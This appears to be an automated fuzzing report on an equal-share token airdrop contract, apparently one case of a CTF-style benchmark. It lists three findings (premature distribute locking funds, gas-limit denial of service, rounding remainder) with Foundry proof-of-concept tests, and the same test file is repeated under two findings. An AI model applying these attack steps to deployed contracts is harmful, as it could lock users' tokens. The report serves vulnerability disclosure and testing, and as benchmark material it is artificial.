# Ultrafuzz report

| Issue id | Title |
| --- | --- |
| H-01 | [[H-01] - Anyone can trigger `distribute` before the airdrop is funded, permanently locking later funding](#h-01---anyone-can-trigger-distribute-before-the-airdrop-is-funded-permanently-locking-later-funding) |
| M-01 | [[M-01] - Unbounded participant loop lets registrations push `distribute` past the block gas limit](#m-01---unbounded-participant-loop-lets-registrations-push-distribute-past-the-block-gas-limit) |
| L-01 | [[L-01] - Integer division leaves undistributable remainder tokens](#l-01---integer-division-leaves-undistributable-remainder-tokens) |

The report contains 3 issues, with severity distribution 1 high, 1 medium, and 1 low.

Ultrafuzz is an automated smart-contract fuzzing campaign assistant. Issues below are machine-generated findings that must be manually validated. This report is not a security review and does not guarantee the protocol is secure.

## Run summary

- Run ID: `ctfbench-case-03-ultrafuzz`
- Repository: `unavailable`
- Commit: `unavailable`
- Elapsed time: `~0m 41s (share of a 7m 38s single-session run over 11 cases)`
- Models used: `Claude (Kiro workflow default model; the exact model version string is not exposed inside the session)`
- Tokens used: `unavailable`
- Estimated spend: `unavailable`
- Audit profile: `default (reduced, manually executed; see run.md)`

Target: `src/Contract.sol`, `Airdrop`, an equal-share token airdrop with a registration deadline.

## [H-01] - Anyone can trigger `distribute` before the airdrop is funded, permanently locking later funding

Attacker can call `distribute` immediately after `registrationDeadline` while the contract holds zero (or only part of the) tokens, which leads to `distributed` being set with `amountPerParticipant` computed from the current balance. Any tokens the sponsor transfers afterwards can never be distributed because `distribute` is one-shot and the contract has no other withdrawal path, so those tokens are locked forever.

### Severity

- **Impact**: High: All airdrop tokens funded after the early call are permanently locked in the contract.
- **Likelihood**: Medium: Requires the sponsor to fund after the deadline or in several transfers; any external account can then call `distribute` first.
- **Source nodes**: `goal-roaming`, `dynamic:threat:lifecycle:premature-distribution`, `state-machine-boundaries`

### Proof of Concept

1. User registers before the deadline.
2. Right after the deadline, Attacker calls `distribute` while the balance is 0.
3. Sponsor transfers 1000 tokens to the airdrop.
4. `distribute` now reverts with `Already distributed`; the 1000 tokens stay in the contract.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "target/Contract.sol";

contract Tok is ERC20 {
    constructor() ERC20("T", "T") { _mint(msg.sender, 1e30); }
}

contract AllEligible is IEligible {
    function isEligible(address) external pure returns (bool) { return true; }
}

contract AirdropTest is Test {
    Tok token;
    Airdrop drop;
    uint256 deadline;

    function setUp() public {
        token = new Tok();
        deadline = block.timestamp + 1 days;
        drop = new Airdrop(address(token), deadline, address(new AllEligible()));
    }

    function test_earlyDistributeLocksLateFunding() public {
        address user = address(0xBEEF);
        vm.prank(user);
        drop.register();
        vm.warp(deadline + 1);
        // anyone calls distribute before the sponsor funds the contract
        vm.prank(address(0xBAD));
        drop.distribute();
        assertTrue(drop.distributed());
        // sponsor funds afterwards: tokens are permanently stuck
        token.transfer(address(drop), 1000e18);
        vm.expectRevert(bytes("Already distributed"));
        drop.distribute();
        assertEq(token.balanceOf(address(drop)), 1000e18);
        assertEq(token.balanceOf(user), 0);
    }

    function test_unboundedParticipantsExceedBlockGas() public {
        for (uint160 i = 1; i <= 1500; i++) {
            vm.prank(address(i + 0x10000));
            drop.register();
        }
        token.transfer(address(drop), 1_000_000e18);
        vm.warp(deadline + 1);
        uint256 g = gasleft();
        drop.distribute();
        uint256 used = g - gasleft();
        emit log_named_uint("gas used for 1501 participants", used);
        assertGt(used, 30_000_000, "distribute exceeds 30M block gas limit");
    }
}
```

### Remediation

Restrict `distribute` to a trusted operator or require a non-zero funded balance (for example `require(balance >= expectedTotal)`), and let participants pull their share with a `claim` function instead of a one-shot push.

## [M-01] - Unbounded participant loop lets registrations push `distribute` past the block gas limit

Attacker can register many eligible addresses which leads to `distribute` iterating over the whole `participants` array in one transaction. With about 1500 participants the call needs over 43M gas, above a 30M block gas limit, so distribution can never execute and every participant's share is locked.

### Severity

- **Impact**: High: If the participant count is large, no one can receive tokens and the funds stay locked.
- **Likelihood**: Low: Requires many addresses to pass the external `isEligible` check, which depends on the eligibility contract.
- **Source nodes**: `dynamic:class:scsvs-dos-gas`, `lifecycle-view-boundaries`

### Proof of Concept

1. 1500 eligible users register.
2. Sponsor funds the airdrop and the deadline passes.
3. `distribute` consumes 43,444,029 gas in the harness, more than a 30M block can hold.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "target/Contract.sol";

contract Tok is ERC20 {
    constructor() ERC20("T", "T") { _mint(msg.sender, 1e30); }
}

contract AllEligible is IEligible {
    function isEligible(address) external pure returns (bool) { return true; }
}

contract AirdropTest is Test {
    Tok token;
    Airdrop drop;
    uint256 deadline;

    function setUp() public {
        token = new Tok();
        deadline = block.timestamp + 1 days;
        drop = new Airdrop(address(token), deadline, address(new AllEligible()));
    }

    function test_earlyDistributeLocksLateFunding() public {
        address user = address(0xBEEF);
        vm.prank(user);
        drop.register();
        vm.warp(deadline + 1);
        // anyone calls distribute before the sponsor funds the contract
        vm.prank(address(0xBAD));
        drop.distribute();
        assertTrue(drop.distributed());
        // sponsor funds afterwards: tokens are permanently stuck
        token.transfer(address(drop), 1000e18);
        vm.expectRevert(bytes("Already distributed"));
        drop.distribute();
        assertEq(token.balanceOf(address(drop)), 1000e18);
        assertEq(token.balanceOf(user), 0);
    }

    function test_unboundedParticipantsExceedBlockGas() public {
        for (uint160 i = 1; i <= 1500; i++) {
            vm.prank(address(i + 0x10000));
            drop.register();
        }
        token.transfer(address(drop), 1_000_000e18);
        vm.warp(deadline + 1);
        uint256 g = gasleft();
        drop.distribute();
        uint256 used = g - gasleft();
        emit log_named_uint("gas used for 1501 participants", used);
        assertGt(used, 30_000_000, "distribute exceeds 30M block gas limit");
    }
}
```

### Remediation

Replace the push loop in `distribute` with a per-participant `claim` that transfers `balance / totalParticipants` once per registered address.

## [L-01] - Integer division leaves undistributable remainder tokens

Sponsor funds the airdrop with an amount not divisible by the participant count, which leads to `balance % totalParticipants` tokens remaining in the contract with no way to recover them.

### Severity

- **Impact**: Low: Only the division remainder (less than one unit per participant) is lost.
- **Likelihood**: High: Happens on most distributions.
- **Source nodes**: `rounding-direction-audit`

### Proof of Concept

1. Three users register; sponsor funds 100 tokens.
2. `distribute` pays 33 each; 1 token remains locked.

### Remediation

No remediation was recorded for this finding, and Ultrafuzz does not infer one. Confirm the root cause in the description and Proof of Concept before designing a fix.

## Property implementation coverage

`unavailable` (stateful invariant pipeline not run in this reduced mode).

## Goal search coverage

Threat goals and class goals were derived per case from the threat model; see the source nodes on each issue.

## Non-production outcomes

| Outcome | Classification | Reason |
| --- | --- | --- |
| A participant whose token transfer reverts blocks everyone | `spec-gated` | With a blocklisting token, one reverting `transfer` reverts the whole `distribute`; support for such tokens is not documented. |
